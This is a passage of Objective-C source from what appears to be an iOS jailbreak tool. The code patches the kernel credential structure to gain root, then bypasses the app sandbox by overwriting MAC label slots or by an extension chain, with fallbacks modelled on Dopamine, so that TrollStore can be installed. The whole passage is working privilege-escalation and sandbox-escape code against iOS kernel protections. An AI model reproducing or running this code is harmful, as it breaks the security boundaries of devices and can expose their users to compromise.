		TIDPELog(@"uid/gid write did not take effect; rerunning Dopamine minimal writes");
		if (!TIDFallbackDopamine(proc, &ucred, config)) goto fail;
		TIDStage(@"pe-ucred-root-ok");
	} else {
		TIDStage(@"pe-ucred-root-ok");
	}
	TIDPELog(@"post-ucred state: uid=%d gid=%d", getuid(), getgid());

	// Sandbox bypass. Default is label-slot write (Dopamine style). Auto tries
	// configured slot, then common slots 0x10/0x8, then experimental extension
	// chain as a last resort. Extension chain is risky on iOS 17 and is only
	// used when explicitly selected or when Auto has exhausted label writes.
	BOOL sandboxCleared = NO;
	if (config.sandboxMode == TIDSandboxBypassModeExtensionChain) {
		sandboxCleared = TIDTrySandboxExtensionChain(proc);
	} else {
		sandboxCleared = TIDTrySandboxLabelSlots(label, config);
		if (!sandboxCleared && config.sandboxMode == TIDSandboxBypassModeAuto) {
			TIDPELog(@"label-slot sandbox bypass did not clear sandbox; trying experimental extension chain");
			sandboxCleared = TIDTrySandboxExtensionChain(proc);
		}
	}

	// P_SUGID and the proc flag write are intentionally omitted. Dopamine's
	// own implementation has `flag &= P_SUGID` and the flag is not needed for
	// uid 0 or for TrollStore installation.
	if (getuid() != 0 || getgid() != 0) {
		TIDPEFail(@"pe-ucred-root-ok", [NSString stringWithFormat:
		    @"root verification failed: uid=%d gid=%d", getuid(), getgid()]);
		goto fail;
	}

	// SAFE-PE-v11: no proc_ro.csflags / CS_PLATFORM_BINARY write. That is the
	// only write into a protected read-only kernel structure and it happens
	// after root, which matches the observed "reboot right after the patch".
	// TrollStore Helper needs root and unsandbox, not platformization.
	TIDStage(@"pe-platformization-skipped");

	if (!sandboxCleared) {
		NSString *reason = nil;
		TIDSandboxProbe(&reason);
		TIDPEFail(@"pe-label-cleared", [NSString stringWithFormat:
		    @"sandbox still active after %@ bypass: %@",
		    (config.sandboxMode == TIDSandboxBypassModeExtensionChain ? @"extension-chain" :
		     config.sandboxMode == TIDSandboxBypassModeLabelSlot ? @"label-slot" :
		     config.sandboxMode == TIDSandboxBypassModeLabelSlotBoth ? @"label-both" : @"auto"),
		    reason ?: @"probe failed"]);
		goto fail;
	}

	TIDStage(@"pe-done-unsandboxed");
	[[TIDLogger sharedLogger] userSuccess:@"Root acquired, sandbox removed"];
	TIDPELog(@"root acquired safely by direct ucred patch (uid=0 gid=0)");
	TIDPELog(@"final PE state: uid=%d gid=%d sandbox=cleared platformization=skipped csflags=untouched", getuid(), getgid());
	TIDRemoveKernelWriteObserver();
	TIDFlushNow();
	return YES;

fail:
	TIDRemoveKernelWriteObserver();
	TIDPELog(@"patch aborted safely; no TrollStore install attempted");
	TIDFlushNow();
	return NO;
}
